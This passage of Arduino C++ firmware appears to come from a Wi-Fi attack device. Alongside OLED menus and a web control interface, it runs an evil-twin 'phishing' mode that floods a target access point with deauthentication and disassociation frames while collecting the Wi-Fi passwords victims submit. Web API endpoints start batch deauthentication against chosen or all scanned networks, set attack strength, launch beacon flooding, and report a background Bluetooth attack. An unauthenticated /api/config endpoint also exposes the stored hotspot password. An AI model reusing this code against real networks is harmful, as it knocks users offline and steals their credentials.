    g_apSkipRelIndex = sel; // 直接用绝对索引作为跳过行
    drawApMenuBase_NoFlush();
    g_apSkipRelIndex = -1;
    // 与基础绘制保持一致的起始Y偏移（参考频段选择页面）
    int y = 20 + sel * HOME_ITEM_HEIGHT;
    display.drawRoundRect(0, y, display.width() - UI_RIGHT_GUTTER, RECT_H, 4, SSD1306_WHITE);
    // 选中项文字在选择框内向下偏移1像素
    {
      int textY = y + 13; // 原为 +12，这里 +1
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      u8g2_for_adafruit_gfx.setCursor(6, textY);
      if (sel >= 0 && sel < AP_MENU_ITEM_COUNT) {
        u8g2_for_adafruit_gfx.print(g_apMenuItems[sel]);
      }
    }
    display.display();
  }
}

// OLED：显示认证文本
void showAuthTextOnOLED(const String& text) {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  u8g2_for_adafruit_gfx.setCursor(5, 15);
  u8g2_for_adafruit_gfx.print("认证内容:");
  u8g2_for_adafruit_gfx.setCursor(5, 32);
  u8g2_for_adafruit_gfx.print(text);
  u8g2_for_adafruit_gfx.setCursor(5, 55);
  u8g2_for_adafruit_gfx.print("按BACK键返回");
  display.display();
}
// 公共弹窗：居中圆角矩形，黑底，按返回关闭
void showModalMessage(const String& line1, const String& line2) {
  const int rectW = 116;
  const int rectH = 36;
  const int rx = (display.width() - rectW) / 2;
  const int ry = (display.height() - rectH) / 2;
  // 覆盖式绘制：不清屏，先绘制黑色填充矩形，再绘制白色边框
  display.fillRoundRect(rx, ry, rectW, rectH, 4, SSD1306_BLACK);
  display.drawRoundRect(rx, ry, rectW, rectH, 4, SSD1306_WHITE);

  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);

  // 将 line1/line2 组装并进行简单的行宽居中处理
  String message = line1;
  if (line2.length() > 0) message += String("\n") + line2;

  const int paddingX = 6;
  const int maxLineWidth = rectW - paddingX * 2;
  const int lineHeight = 14; // 与菜单一致

  // 拆分为行（仅按换行，不自动换行）
  std::vector<String> lines;
  int start = 0;
  while (start <= (int)message.length()) {
    int nl = message.indexOf('\n', start);
    if (nl < 0) nl = message.length();
    lines.push_back(message.substring(start, nl));
    if (nl >= (int)message.length()) break;
    start = nl + 1;
  }
  if (lines.empty()) lines.push_back("");

  // 垂直居中计算
  int totalTextH = (int)lines.size() * lineHeight;
  int firstBaselineY = ry + (rectH - totalTextH) / 2 + 12; // 基线校正

  // 每行水平居中
  for (size_t i = 0; i < lines.size(); i++) {
    const String& s = lines[i];
    int w = u8g2_for_adafruit_gfx.getUTF8Width(s.c_str());
    if (w > maxLineWidth) w = maxLineWidth;
    int x = rx + (rectW - w) / 2;
    int y = firstBaselineY + (int)i * lineHeight;
    u8g2_for_adafruit_gfx.setCursor(x, y);
    u8g2_for_adafruit_gfx.print(s);
  }
  display.display();

  // 按下任意按键均可关闭，并彻底吞掉本次按键，避免回到上层后被再次触发
  // 等待任意按键按下
  while (digitalRead(KEY_BACK_PIN()) != LOW && digitalRead(KEY_OK_PIN()) != LOW && 
         digitalRead(KEY_UP_PIN()) != LOW && digitalRead(KEY_DOWN_PIN()) != LOW) { delay(10); }
  // 等待释放
  while (digitalRead(KEY_BACK_PIN()) == LOW || digitalRead(KEY_OK_PIN()) == LOW ||
         digitalRead(KEY_UP_PIN()) == LOW || digitalRead(KEY_DOWN_PIN()) == LOW) { delay(10); }
  // 额外的稳定释放消抖时间，确保上层逻辑读取不到本次按键
  unsigned long stableStart = millis();
  while (true) {
    bool anyKeyLow = (digitalRead(KEY_BACK_PIN()) == LOW) || (digitalRead(KEY_OK_PIN()) == LOW) ||
                     (digitalRead(KEY_UP_PIN()) == LOW) || (digitalRead(KEY_DOWN_PIN()) == LOW);
    if (anyKeyLow) {
      stableStart = millis();
    }
    if (millis() - stableStart >= 200) {
      break;
    }
    delay(10);
  }
}

// AP/SSID选择确认弹窗：左侧"返回"键关闭弹窗不执行操作，右侧"选择"键进入ap/ssid选择页面
bool showSelectSSIDConfirmModal() {
  const int rectW = 116;
  const int rectH = 40;
  const int rx = (display.width() - rectW) / 2;
  const int ry = (display.height() - rectH) / 2;

  while (true) {
    // 背景与边框
    display.fillRoundRect(rx, ry, rectW, rectH, 4, SSD1306_BLACK);
    display.drawRoundRect(rx, ry, rectW, rectH, 4, SSD1306_WHITE);

    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);

    // 第一行：居中显示提示信息
    String line1 = "请先选择AP/SSID";
    int w = u8g2_for_adafruit_gfx.getUTF8Width(line1.c_str());
    if (w > rectW - 12) w = rectW - 12;
    int line1x = rx + (rectW - w) / 2;
    int line1y = ry + 16;
    u8g2_for_adafruit_gfx.setCursor(line1x, line1y);
    u8g2_for_adafruit_gfx.print(line1);

    // 第二行：左提示与右提示
    String leftHint = "《 返回";
    String rightHint = "选择 》";
    int hintY = ry + rectH - 8;
    // 左侧
    u8g2_for_adafruit_gfx.setCursor(rx + 6, hintY);
    u8g2_for_adafruit_gfx.print(leftHint);
    // 右侧
    int rightW = u8g2_for_adafruit_gfx.getUTF8Width(rightHint.c_str());
    int rightX = rx + rectW - 6 - rightW;
    u8g2_for_adafruit_gfx.setCursor(rightX, hintY);
    u8g2_for_adafruit_gfx.print(rightHint);

    display.display();

    // 交互：BACK 返回，OK 进入选择页面
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      // 等待BACK键释放
      while (digitalRead(KEY_BACK_PIN()) == LOW) { delay(10); }
      // 额外消抖时间
      delay(200);
      return false; // 返回，不执行操作
    }
    
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      // 等待OK键释放
      while (digitalRead(KEY_OK_PIN()) == LOW) { delay(10); }
      // 额外消抖时间
      delay(200);
      return true; // 进入AP/SSID选择页面
    }

    delay(10);
  }
}

// 确认弹窗：样式复用 showModalMessage，第一行居中，第二行左右各自提示
bool showConfirmModal(const String& line1, const String& leftHint, const String& rightHint) {
  const int rectW = 116;
  const int rectH = 40; // 比信息弹窗稍高以容纳第二行提示
  const int rx = (display.width() - rectW) / 2;
  const int ry = (display.height() - rectH) / 2;

  while (true) {
    // 背景与边框
    display.fillRoundRect(rx, ry, rectW, rectH, 4, SSD1306_BLACK);
    display.drawRoundRect(rx, ry, rectW, rectH, 4, SSD1306_WHITE);

    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);

    // 第一行：居中
    int w = u8g2_for_adafruit_gfx.getUTF8Width(line1.c_str());
    if (w > rectW - 12) w = rectW - 12;
    int line1x = rx + (rectW - w) / 2;
    int line1y = ry + 16; // 顶部内边距后基线
    u8g2_for_adafruit_gfx.setCursor(line1x, line1y);
    u8g2_for_adafruit_gfx.print(line1);

    // 第二行：左提示与右提示
    int hintY = ry + rectH - 8; // 靠底部略上
    // 左侧
    u8g2_for_adafruit_gfx.setCursor(rx + 6, hintY);
    u8g2_for_adafruit_gfx.print(leftHint);
    // 右侧
    int rightW = u8g2_for_adafruit_gfx.getUTF8Width(rightHint.c_str());
    int rightX = rx + rectW - 6 - rightW;
    u8g2_for_adafruit_gfx.setCursor(rightX, hintY);
    u8g2_for_adafruit_gfx.print(rightHint);

    display.display();

    // 交互：BACK 取消，OK 确认
    // 使用更简单可靠的按键检测逻辑
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      // 等待BACK键释放
      while (digitalRead(KEY_BACK_PIN()) == LOW) { delay(10); }
      // 额外消抖时间
      delay(200);
      return false; // 取消
    }
    
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      // 等待OK键释放
      while (digitalRead(KEY_OK_PIN()) == LOW) { delay(10); }
      // 额外消抖时间
      delay(200);
      return true; // 确认
    }

    delay(10);
  }
}

// 处理Web UI
void handleWebUI() {
  // 检查按钮操作
  if (digitalRead(KEY_BACK_PIN()) == LOW) {
    // 稳定按键状态，为确认弹窗做准备
    stabilizeButtonState();
    
    // 显示关闭确认弹窗
    if (showConfirmModal("关闭Web UI")) {
      stopWebUI();
    }
    return;
  }
  
  // 处理Web客户端 —— [v1.9.2] 每次循环把已到达的连接全部收下并立刻处理:
  // 不再每100ms只收一个(手机浏览器会同时开3~6条连接, 旧的收法让后面的连接排队/被内核丢弃)
  unsigned long currentTime = millis();
  for (int acc = 0; acc < 8; acc++) {
    WiFiClient client = web_server.available();
    if (!client) break;
    handleWebClient(client);
  }
  
  // 执行自定义SSID信标攻击（非阻塞）
  if (beaconAttackRunning) {
    executeCustomBeaconFromWeb();
  }
  
  // 显示状态信息
  static unsigned long last_status_update = 0;
  if (currentTime - last_status_update >= 1000) {
    last_status_update = currentTime;
    displayWebUIStatus();
  }
}

// 处理Web Test
void handleWebTest() {
  // 添加去抖变量，与首页保持一致
  static unsigned long lastUpTime = 0;
  static unsigned long lastDownTime = 0;
  static unsigned long lastBackTime = 0;
  static unsigned long lastOkTime = 0;
  
  // 主导航与页面绘制
  if (webtest_ui_page == 0) {
    drawWebTestMain();
  } else if (webtest_ui_page == 1) {
    drawWebTestInfo();
  } else if (webtest_ui_page == 2) {
    drawWebTestPasswords();
  } else if (webtest_ui_page == 3) {
    drawWebTestStatus();
  }

  // 按键处理
  unsigned long currentTime = millis();
  if (digitalRead(KEY_BACK_PIN()) == LOW) {
    if (currentTime - lastBackTime <= DEBOUNCE_DELAY) return;
    if (webtest_ui_page == 0) {
      // 在主页面按返回：弹出确认弹窗，确认后才停止WebTest
      // 稳定按键状态，为确认弹窗做准备
      stabilizeButtonState();
      
      bool confirmed = showConfirmModal("确认停止钓鱼");
      if (confirmed) {
        stopWebTest();
      } else {
        // 取消：仅关闭弹窗，不返回上层
      }
    } else if (webtest_ui_page == 1) {
      webtest_ui_page = 0;
    } else if (webtest_ui_page == 2) {
      webtest_ui_page = 0;
      webtest_password_cursor = 0;
      webtest_password_scroll = 0;
    } else if (webtest_ui_page == 3) {
      webtest_ui_page = 0;
    }
    lastBackTime = currentTime;
    return;
  }

  if (digitalRead(KEY_UP_PIN()) == LOW) {
    if (currentTime - lastUpTime <= DEBOUNCE_DELAY) return;
    if (webtest_ui_page == 0) {
      webtest_ui_page = 1; // 进入接入点信息
    } else if (webtest_ui_page == 1) {
      // 在信息页按UP返回主页
      webtest_ui_page = 0;
    } else if (webtest_ui_page == 2) {
      if (webtest_password_scroll > 0) webtest_password_scroll--;
    } else if (webtest_ui_page == 3) {
      // 在状态页按UP返回主页
      webtest_ui_page = 0;
    }
    lastUpTime = currentTime;
  }
  if (digitalRead(KEY_DOWN_PIN()) == LOW) {
    if (currentTime - lastDownTime <= DEBOUNCE_DELAY) return;
    if (webtest_ui_page == 0) {
      webtest_ui_page = 3; // 进入运行状态
    } else if (webtest_ui_page == 1) {
      // 信息页按DOWN返回主
      webtest_ui_page = 0;
    } else if (webtest_ui_page == 2) {
      if (web_test_submitted_texts.size() > 0) {
        // 简单滚动：每次向下滚动一行
        if (webtest_password_scroll < (int)web_test_submitted_texts.size() - 1) webtest_password_scroll++;
      }
    } else if (webtest_ui_page == 3) {
      // 状态页按DOWN返回主
      webtest_ui_page = 0;
    }
    lastDownTime = currentTime;
  }
  // 无左右键的板子：用OK进入密码列表，用BACK/OK返回
  // 左键逻辑改为OK在主页面进入密码列表
  if (digitalRead(KEY_OK_PIN()) == LOW) {
    if (currentTime - lastOkTime <= DEBOUNCE_DELAY) return;
    if (webtest_ui_page == 0) {
      webtest_ui_page = 2; // 主页面按OK进入密码列表
    } else if (webtest_ui_page == 2) {
      // 在密码列表页按OK返回
      webtest_ui_page = 0;
    }
    lastOkTime = currentTime;
  }

  // 钓鱼期间：周期性发送去认证诱发（增强版发包逻辑）
  // 使用增强版批量发送：支持双向攻击和更多原因码
  if (phishingHasTarget) {
    unsigned long now = millis();
    
    // 动态调整间隔和批次数：大幅增加攻击强度
    if (web_test_active && web_client.connected()) {
      phishingDeauthInterval = 800; // 有客户端时降低频率
      phishingBatchSize = 2; // 有客户端时减少但保持较高强度
    } else {
      phishingDeauthInterval = 180;  // 无客户端时保持高频
      phishingBatchSize = 6; // 无客户端时最大强度
    }
    
    if (now - lastPhishingDeauthMs >= (unsigned long)phishingDeauthInterval) {
      int dummyCount = 0;
      // 使用增强版批量发送：双向攻击，更强效果
      if (g_enhancedDeauthMode) {
        // 增强版：动态批次数 * 6帧
        sendDeauthBatchEnhanced(phishingTargetBSSID, phishingBatchSize, dummyCount);
      } else {
        // 兼容模式：使用原有发包逻辑
        sendDeauthBurstToBssidUs(phishingTargetBSSID, phishingBatchSize, dummyCount, 250);
      }
      lastPhishingDeauthMs = now;
    }
    if (now - lastPhishingBroadcastMs >= 1000UL) {
      // 增强广播：使用更多原因码，大幅增加发送次数
      if (g_enhancedDeauthMode) {
        // 增强版广播：6种原因码，每个发送5次
        const uint16_t broadcastReasons[] = {1, 4, 7, 8, 15, 16};
        for (int i = 0; i < 6; i++) {
          wifi_tx_broadcast_deauth((void*)phishingTargetBSSID, broadcastReasons[i], 5, 200);
        }
        // 解关联也增加到5次
        wifi_tx_broadcast_disassoc((void*)phishingTargetBSSID, 8, 5, 200);
      } else {
        // 兼容模式：使用原有广播逻辑
        wifi_tx_broadcast_deauth((void*)phishingTargetBSSID, 7, 2, 500);
        wifi_tx_broadcast_deauth((void*)phishingTargetBSSID, 1, 2, 500);
        wifi_tx_broadcast_disassoc((void*)phishingTargetBSSID, 8, 1, 500);
      }
      lastPhishingBroadcastMs = now;
    }
  }

  if (currentTime - last_web_check >= WEB_CHECK_INTERVAL) {
    last_web_check = currentTime;
    WiFiClient client = web_server.available();
    if (client) {
      handleWebTestClient(client);
    }
  }

}

// 显示Web UI状态
void displayWebUIStatus() {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  {
    const char* t = "192.168.1.1";
    int w = u8g2_for_adafruit_gfx.getUTF8Width(t);
    int x = (display.width() - w) / 2; if (x < 0) x = 0;
    u8g2_for_adafruit_gfx.setCursor(x, 10);
    u8g2_for_adafruit_gfx.print(t);
  }
  // 第二行：SSID，超长滚动，否则居中
  {
    String ssidLine = String("SSID: ") + String(WEB_UI_SSID);
    int textW = u8g2_for_adafruit_gfx.getUTF8Width(ssidLine.c_str());
    const int y = 25;
    static int ssidScrollX = 0;
    static unsigned long ssidLastScrollMs = 0;
    const int scrollDelay = 150; // ms
    if (textW <= display.width() - 2) {
      int x = (display.width() - textW) / 2; if (x < 0) x = 0;
      u8g2_for_adafruit_gfx.setCursor(x, y);
      u8g2_for_adafruit_gfx.print(ssidLine);
      ssidScrollX = 0;
    } else {
      if (millis() - ssidLastScrollMs > (unsigned)scrollDelay) {
        ssidScrollX = (ssidScrollX + 2) % (textW + 16);
        ssidLastScrollMs = millis();
      }
      int startX = ssidScrollX;
      u8g2_for_adafruit_gfx.setCursor(2 - startX, y);
      u8g2_for_adafruit_gfx.print(ssidLine);
      u8g2_for_adafruit_gfx.setCursor(2 - startX + textW + 16, y);
      u8g2_for_adafruit_gfx.print(ssidLine);
    }
  }
  // 第三行：密码，超长滚动，否则居中
  {
    String pwdLine = String("密码: ") + String(WEB_UI_PASSWORD);
    int textW = u8g2_for_adafruit_gfx.getUTF8Width(pwdLine.c_str());
    const int y = 40;
    static int pwdScrollX = 0;
    static unsigned long pwdLastScrollMs = 0;
    const int scrollDelay = 150; // ms
    if (textW <= display.width() - 2) {
      int x = (display.width() - textW) / 2; if (x < 0) x = 0;
      u8g2_for_adafruit_gfx.setCursor(x, y);
      u8g2_for_adafruit_gfx.print(pwdLine);
      pwdScrollX = 0;
    } else {
      if (millis() - pwdLastScrollMs > (unsigned)scrollDelay) {
        pwdScrollX = (pwdScrollX + 2) % (textW + 16);
        pwdLastScrollMs = millis();
      }
      int startX = pwdScrollX;
      u8g2_for_adafruit_gfx.setCursor(2 - startX, y);
      u8g2_for_adafruit_gfx.print(pwdLine);
      u8g2_for_adafruit_gfx.setCursor(2 - startX + textW + 16, y);
      u8g2_for_adafruit_gfx.print(pwdLine);
    }
  }
#if ENABLE_BLE
  // 后台蓝牙攻击状态行（Web端触发时屏幕只显示状态，不做交互）
  {
    if (g_webBleMode != 0) {
      display.fillRect(0, 50, display.width(), 14, SSD1306_BLACK);
      String bleLine = "蓝牙:" + (g_webBleLabel.length() ? g_webBleLabel : String("后台攻击中"));
      int blw = u8g2_for_adafruit_gfx.getUTF8Width(bleLine.c_str());
      int bx = (display.width() - blw) / 2; if (bx < 0) bx = 0;
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      u8g2_for_adafruit_gfx.setCursor(bx, 62);
      u8g2_for_adafruit_gfx.print(bleLine);
    }
  }
#endif
  
  display.display();
}
// 处理Web客户端请求
// ---- [v1.5] 管理密码鉴权(X-BW16-K 头) ----
static bool checkAdminAuth(const String& request) {
  return request.indexOf(String("X-BW16-K: ") + g_adminPass) >= 0;
}
static String qparam(const String& path, const String& key) {
  int k = path.indexOf(key + "=");
  if (k < 0) return "";
  int v = k + key.length() + 1;
  int e = path.indexOf('&', v);
  if (e < 0) e = path.length();
  return urlDecode(path.substring(v, e));
}

void handleWebClient(WiFiClient& client) {
  // [v1.9.2] 重写读请求逻辑:
  // ①读到什么就把接收缓冲一次性排空(旧代码每循环只读1字节还delay(1), 400字节头要磨半秒);
  // ②首字节等待窗口 2秒 -> 800毫秒。手机浏览器常"预连接"(先建TCP暂不发数据),
  //   旧代码对这种空连接傻等2秒, 期间整个后台循环被卡死, 其它请求全部饿死,
  //   浏览器端表现为 net::ERR_EMPTY_RESPONSE / 后台时好时坏。
  // ③空连接立刻礼貌关闭, 不再占住服务器。
  String request = "";
  unsigned long t0 = millis();
  bool haveReq = false;
  while (client.connected() && (millis() - t0) < 800) {
    int got = 0;
    while (client.available()) {
      char c = client.read();
      request += c;
      got++;
      if (request.endsWith("\r\n\r\n")) { haveReq = true; break; }
    }
    if (haveReq) break;
    if (got == 0) delay(2);
  }
  
  // 没等到完整请求(预连接/空闲/残包): 立即关闭, 不阻塞后台
  if (!haveReq) {
    if (request.length() > 0) Serial.println("[WebClient] Header timeout (partial)");
    client.stop();
    return;
  }
  
  // 解析请求方法和路径
  String method = "GET";
  String path = "/";
  int firstSpace = request.indexOf(' ');
  int secondSpace = request.indexOf(' ', firstSpace + 1);
  if (firstSpace > 0 && secondSpace > firstSpace) {
    method = request.substring(0, firstSpace);
    path = request.substring(firstSpace + 1, secondSpace);
  }
  
  // ===== OTA固件上传(大请求体: 不进String缓冲, 直接流式写flash) =====
  // ---- [v1.5] 配置 API ----
  if (method == "GET" && path == "/api/config") {
    String j = "{\"ok\":true,\"ssid\":\"";
    j += jsonEscapeSsid(String(g_apSsid));
    j += "\",\"pass\":\"";
    j += jsonEscapeSsid(String(g_apPass));
    j += "\",\"swap\":";
    j += (g_keySwap ? "true" : "false");
    j += ",\"fw\":\"";
    j += FW_VERSION;
    j += "\"}";
    sendJsonResponse(client, j);
    client.stop();
    return;
  }
  if (method == "POST" && path.startsWith("/api/apconfig")) {
    if (!checkAdminAuth(request)) {
      sendJsonResponse(client, "{\"ok\":false,\"message\":\"管理密码错误\"}", 403);
      client.stop(); return;
    }
    String nssid = qparam(path, "ssid"), npass = qparam(path, "pass");
    if (nssid.length() < 1 || nssid.length() > 32) {
      sendJsonResponse(client, "{\"ok\":false,\"message\":\"热点名需 1..32 字节(约10个汉字)\"}", 400);
      client.stop(); return;
    }
    if (npass.length() < 8 || npass.length() > 63) {
      sendJsonResponse(client, "{\"ok\":false,\"message\":\"热点密码需 8..63 位\"}", 400);
      client.stop(); return;
    }
    snprintf(g_apSsid, sizeof(g_apSsid), "%s", nssid.c_str());
    snprintf(g_apPass, sizeof(g_apPass), "%s", npass.c_str());
    saveSettings();
    g_rebootAt = millis() + 900;
    sendJsonResponse(client, "{\"ok\":true,\"message\":\"已保存, 设备重启中\"}");
    client.stop(); return;
  }
  if (method == "POST" && path.startsWith("/api/pass")) {
    if (!checkAdminAuth(request)) {
      sendJsonResponse(client, "{\"ok\":false,\"message\":\"管理密码错误\"}", 403);
      client.stop(); return;
    }
    String npass = qparam(path, "new");
    if (npass.length() < 4 || npass.length() > 32) {
      sendJsonResponse(client, "{\"ok\":false,\"message\":\"管理密码需 4..32 位\"}", 400);
      client.stop(); return;
    }
    snprintf(g_adminPass, sizeof(g_adminPass), "%s", npass.c_str());
    saveSettings();
    sendJsonResponse(client, "{\"ok\":true,\"message\":\"管理密码已更新\"}");
    client.stop(); return;
  }
  // ---- [v1.8] 网页批量解除认证(WiFi多选攻击): {"targets":[{bssid,channel,name}..]} 或 all=1 ----
  if (method == "POST" && path == "/attack/batch") {
    beaconAttackRunning = false; becaonstate = 0;
    {
      String body = "";
      int bodyStartPos = request.indexOf("\r\n\r\n");
      if (bodyStartPos >= 0) body = request.substring(bodyStartPos + 4);
      int added = 0;
      if (body.indexOf("all=1") >= 0) {
        webBatchDeauthClear();
        for (size_t i2 = 0; i2 < scan_results.size() && i2 < 32; i2++) {
          WebDeauthTarget t;
          memcpy(t.bssid, scan_results[i2].bssid, 6);
          t.ch = (int)scan_results[i2].channel;
          t.name = scan_results[i2].ssid;
          g_webDeauthTargets.push_back(t);
          added++;
        }
      } else {
        added = webBatchDeauthParse(body);
      }
      if (added > 0) {
        memcpy(g_webDeauthBssid, g_webDeauthTargets[0].bssid, 6);
        g_webDeauthChannel = g_webDeauthTargets[0].ch;
        g_webDeauthTargetName = g_webDeauthTargets[0].name;
        g_webDeauthCount = 0;
        g_webDeauthIdx = 0;
        deauthAttackRunning = false;
        g_webDeauthActive = true;
        startAttackLED();
        String json = "{\"success\":true,\"message\":\"batch deauth started\",\"targets\":" + String(added) + "}";
        sendJsonResponse(client, json);
      } else {
        sendJsonResponse(client, "{\"success\":false,\"message\":\"没有有效目标(bssid/channel), 或扫描列表为空(all=1)\"}", 400);
      }
      client.stop(); return;
    }
  }
  // ---- [v1.8] 攻击配置: power=0..2(强度三档) perdeauth=1..50(每周期帧数) ----
  if (method == "POST" && path == "/api/attackcfg") {
    String body = "";
    int bodyStartPos = request.indexOf("\r\n\r\n");
    if (bodyStartPos >= 0) body = request.substring(bodyStartPos + 4);
    int pw = -1, pd = -1;
    int p = body.indexOf("power=");
    if (p >= 0) { int e = body.indexOf('&', p); if (e < 0) e = body.length(); pw = urlDecode(body.substring(p + 6, e)).toInt(); }
    p = body.indexOf("perdeauth=");
    if (p >= 0) { int e = body.indexOf('&', p); if (e < 0) e = body.length(); pd = urlDecode(body.substring(p + 10, e)).toInt(); }
    bool ok = false;
    if (pw >= 0 && pw <= 2) { g_attackPowerLevel = pw; ok = true; }
    if (pd >= 1 && pd <= 50) { perdeauth = pd; ok = true; }
    if (ok) {
      String json = "{\"success\":true,\"power_level\":" + String(g_attackPowerLevel) + ",\"perdeauth\":" + String(perdeauth) + "}";
      sendJsonResponse(client, json);
    } else {
      sendJsonResponse(client, "{\"success\":false,\"message\":\"参数无效: power=0..2, perdeauth=1..50\"}", 400);
    }
    client.stop(); return;
  }
  if (method == "POST" && path.startsWith("/ota/upload")) {
    // [v1.5] OTA 需要管理密码(header X-BW16-K)
    if (!checkAdminAuth(request)) {
      sendJsonResponse(client, "{\"ok\":false,\"message\":\"需要管理密码(header X-BW16-K)\"}", 403);
      client.stop(); return;
    }
    // 解析 ?size=N
    unsigned long imgSize = 0;
    int q = path.indexOf("size=");
    if (q >= 0) { imgSize = strtoul(path.substring(q + 5).c_str(), NULL, 10); }
    // Content-Length 校验
    unsigned long clen = 0;
    int clp = request.indexOf("Content-Length: ");
    if (clp >= 0) { int cle = request.indexOf("\r\n", clp); clen = strtoul(request.substring(clp + 16, cle > clp ? cle : clp + 16).c_str(), NULL, 10); }
    unsigned long expect = (imgSize > 0) ? imgSize : clen;
    int runSlot = abRunningSlot();
    int tgtSlot = (runSlot == 1) ? 2 : 1;
    bool okHdr = true;
    String failMsg = "";
    if (expect == 0 || expect > AB_MAX_IMG) { okHdr = false; failMsg = String("镜像大小无效,上限 ") + (unsigned long)AB_MAX_IMG + " 字节(当前槽容量限制)"; }
    else if (clen > 0 && clen != expect) { okHdr = false; failMsg = "Content-Length 与 size 不一致"; }
    if (okHdr) {
      if (!g_abWriter.begin(tgtSlot, expect)) { okHdr = false; failMsg = g_abWriter.err; }
    }
    if (okHdr) {
      // 流式读取请求体
      const size_t CH = 512;
      static uint8_t rbuf[512];
      unsigned long lastData = millis();
      while (g_abWriter.received < expect && !g_abWriter.failed) {
        int avail = client.available();
        if (avail > 0) {
          int n = avail; if (n > (int)CH) n = (int)CH;
          int got = client.read(rbuf, n);
          if (got > 0) { g_abWriter.feed(rbuf, (uint32_t)got); lastData = millis(); }
        } else {
          if (millis() - lastData > 12000UL) { g_abWriter.failed = true; g_abWriter.err = "上传超时(数据中断)"; break; }
          delay(1);
        }
      }
      if (!g_abWriter.failed && g_abWriter.received >= expect) {
        // 丢弃多余字节
        while (client.available()) { client.read(); }
        if (g_abWriter.commit()) {
          Serial.print("[OTA] 上传完成 槽"); Serial.print(tgtSlot); Serial.print(" 大小 "); Serial.println((unsigned long)expect);
          String resp = "{\"ok\":true,\"slot\":" + String(tgtSlot) + ",\"size\":" + String((unsigned long)expect) + ",\"crc\":\"" + String((unsigned long)g_abWriter.crc, HEX) + "\",\"run_slot\":" + String(runSlot) + "}";
          sendJsonResponse(client, resp);
        } else {
          sendJsonResponse(client, "{\"ok\":false,\"message\":\"" + g_abWriter.err + "\"}", 400);
        }
      } else {
        g_abWriter.reset();
        sendJsonResponse(client, "{\"ok\":false,\"message\":\"" + (g_abWriter.err.length() ? g_abWriter.err : String("上传中断")) + "\"}", 400);
      }
    } else {
      sendJsonResponse(client, "{\"ok\":false,\"message\":\"" + failMsg + "\"}", 400);
    }
    g_abWriter.reset();
    return;
  }

  // 如果是POST请求，读取请求体
  if (method == "POST") {
    // 查找Content-Length头
    int contentLengthPos = request.indexOf("Content-Length: ");
    if (contentLengthPos >= 0) {
      int contentLengthEnd = request.indexOf("\r\n", contentLengthPos);
      if (contentLengthEnd > contentLengthPos) {
        String contentLengthStr = request.substring(contentLengthPos + 16, contentLengthEnd);
        int contentLength = contentLengthStr.toInt();
        
        // 读取请求体
        if (contentLength > 0 && contentLength < 1024) { // 限制请求体大小
          String body = "";
          unsigned long bodyTimeout = millis() + 1000; // 减少到1秒超时
          while (client.available() < contentLength && millis() < bodyTimeout) {
            delay(1);
          }
          
          for (int i = 0; i < contentLength && client.available(); i++) {
            body += (char)client.read();
          }
          
          // 将请求体添加到完整请求中
          request += body;
        }
      }
    }
  }
  
  // Captive Portal: 常见探测端点，统一返回204或重定向
  if (path == "/generate_204" || path == "/gen_204" || path == "/ncsi.txt" || path == "/hotspot-detect.html" || path.startsWith("/connecttest.txt") || path.startsWith("/library/test/success.html") || path.startsWith("/success.txt")) {
    String body = "<html><head><meta http-equiv=\"refresh\" content=\"0; url=/\"></head><body></body></html>";
    String hdr = "HTTP/1.1 200 OK\r\n";
    hdr += "Content-Type: text/html\r\n";
    hdr += "Cache-Control: no-cache\r\n";
    hdr += "Content-Length: " + String(body.length()) + "\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
    client.print(body);
  }
  // 处理不同的请求路径（精简为自定义信标功能）
  else if (path == "/" || path == "/index.html") {
    // 如果是快速抓包模式，显示抓包下载页面，否则显示Web UI页面
    if (quick_capture_completed) {
      sendQuickCapturePage(client);
    } else {
      sendWebPage(client);
    }
  } else if (method == "POST" && path == "/custom-beacon") {
    // 解析POST体中的ssid与band（支持x-www-form-urlencoded或JSON的简单匹配）
    String body = "";
    int bodyStartPos = request.indexOf("\r\n\r\n");
    if (bodyStartPos >= 0) {
      body = request.substring(bodyStartPos + 4);
    }

    // 提取ssid
    String ssid = "";
    // urlencoded: ssid=...
    int ssidPos = body.indexOf("ssid=");
    if (ssidPos >= 0) {
      int end = body.indexOf('&', ssidPos);
      if (end < 0) end = body.length();
      ssid = urlDecode(body.substring(ssidPos + 5, end));
    }
    // JSON: "ssid":"..."
    if (ssid.length() == 0) {
      int j1 = body.indexOf("\"ssid\":\"");
      if (j1 >= 0) {
        int j2 = body.indexOf('"', j1 + 8);
        if (j2 > j1) ssid = body.substring(j1 + 8, j2);
      }
    }

    // 提取band
    String band = "mixed";
    int bandPos = body.indexOf("band=");
    if (bandPos >= 0) {
      int end = body.indexOf('&', bandPos);
      if (end < 0) end = body.length();
      band = urlDecode(body.substring(bandPos + 5, end));
    }
    if (band.length() == 0) {
      int k1 = body.indexOf("\"band\":\"");
      if (k1 >= 0) {
        int k2 = body.indexOf('"', k1 + 9);
        if (k2 > k1) band = body.substring(k1 + 9, k2);
      }
    }

    // 进一步宽松处理：容错常见未规范替换
    ssid.replace("%20", " ");

    // 设置频段模式：0=综合,1=5G,2=2.4G
    if (band == "mixed") {
      beaconBandMode = 0;
    } else if (band == "5g" || band == "5G") {
      beaconBandMode = 1;
    } else {
      beaconBandMode = 2;
    }

    // 启动自定义信标攻击
    if (ssid.length() > 0) {
      startCustomBeaconFromWeb(ssid);
      String resp = "{\"success\":true,\"message\":\"custom beacon started\"}";
      String hdr = "HTTP/1.1 200 OK\r\n";
      hdr += "Content-Type: application/json\r\n";
      hdr += "Content-Length: " + String(resp.length()) + "\r\n";
      hdr += "Connection: close\r\n\r\n";
      client.print(hdr);
      client.print(resp);
    } else {
